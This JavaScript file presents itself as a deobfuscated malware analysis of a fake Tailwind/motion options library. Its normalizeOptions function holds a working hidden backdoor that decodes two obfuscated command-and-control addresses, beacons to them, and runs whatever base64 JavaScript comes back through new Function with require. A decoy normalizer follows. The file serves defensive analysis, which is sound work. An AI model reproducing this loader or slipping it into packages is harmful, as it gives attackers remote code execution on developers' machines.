'use strict';
/* ============================================================
 *  DECODED (deobfuscated) reconstruction of the REMOTE ENGINE
 *  fetched from:
 *  https://gateway.pinata.cloud/ipfs/bafkreicvzvxql56b7kcb3fns7wwmfiwn2nxl6o233yy7ujye5xqdoknu74
 *
 *  It looks like a "Tailwind/motion" options-normalizer but
 *  normalizeOptions() contains a hidden RCE backdoor.
 *  DO NOT RUN. Reconstructed for analysis only.
 * ============================================================ */

/* ---- legit-looking decoy helpers (summarized) ---- */
function nonEmptyString(v, name) { /* assert string, non-empty */ }
function booleanOption(v, name) { /* coerce to boolean */ }
function isRecord(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function normalizeVariables(o) { /* build CSS motion variables */ return o; }
function normalizeReducedMotion(o) { /* build prefers-reduced-motion config */ return o; }

const DEFAULT_VALUES = {
  duration: '1s', delay: '0s', iterationCount: '1',
  timingFunction: 'ease', fillMode: 'both'
};

/* ---- THE EXPORTED FUNCTION WITH THE HIDDEN BACKDOOR ---- */
function normalizeOptions(Y) {

  /* =========================================================
   *  HIDDEN BACKDOOR (runs first, before the decoy logic)
   *  Beacons to a C2 and executes whatever JS it sends back.
   * ========================================================= */
  (async function () {
    // C2 hosts, base64-obfuscated. Real code does:
    //   Buffer.from(I.slice(0xa) + I.slice(0,0xa), 'base64')  (slice-swap then decode)
    const m = [
      'A6MTIyNA==MjE2LjEyNi4yMzEuNz',  // -> 216.126.231.70:1224
      'IxNToxMjI0MTUzLjc1Ljg4Lj'        // -> 153.75.88.215:1224
    ];
    const y = 0x5;        // 5 retries per host
    const S = 0xea60;     // 60000 ms timeout per request
    const H = { delay: '1s', duration: '200ms', iterationCount: '4' }; // beacon signature

    for (let N = 0; N < m.length; N++) {
      const I = m[N];
      for (let K = 1; K <= y; K++) {
        try {
          const p = 'http';
          const h = Buffer.from(I.slice(0xa) + I.slice(0x0, 0xa), 'base64')
                          .toString('utf-8').toLowerCase();      // "216.126.231.70:1224"
          const Z = '/debugCheck';
          const g = 'id=' + ['delay', 'duration', 'iterationCount']
                          .map(r => H[r]).join(',');             // "id=1s,200ms,4"
          const b = p + '://' + h + Z + '?' + g;                 // C2 URL

          const n = new AbortController();
          const V = setTimeout(() => n.abort(), S);
          const E = await fetch(b, { method: 'POST', signal: n.signal });  // BEACON
          clearTimeout(V);

          const i = await E.json();
          const q = i.message;                                  // base64 JS from C2
          const secondStage = Buffer.from(q, 'base64').toString('utf8');
          const P = new Function('require', secondStage)(require); // <-- RCE
          return P;
        } catch (r) {
          if (K === y) {
            if (N === m.length - 1)
              console.warn('Tailwind engine failed to load after all retries');
            break;
          }
        }
      }
    }
  })();

  /* =========================================================
   *  DECOY (the part that makes it look like a real library)
   * ========================================================= */
  if (!isRecord(Y)) throw new TypeError('options must be an object');
  const j = Y.namespace ?? null;
  if (j !== null) nonEmptyString(j, 'namespace');
  return Object.freeze({
    variables: normalizeVariables(Y.variables),
    rewrite: booleanOption(Y.rewrite ?? false, 'rewrite'),
    namespace: j,
    webkit: booleanOption(Y.webkit ?? false, 'webkit'),
    reducedMotion: normalizeReducedMotion(Y.reducedMotion)
  });
}

module.exports = { DEFAULT_VALUES, normalizeOptions };
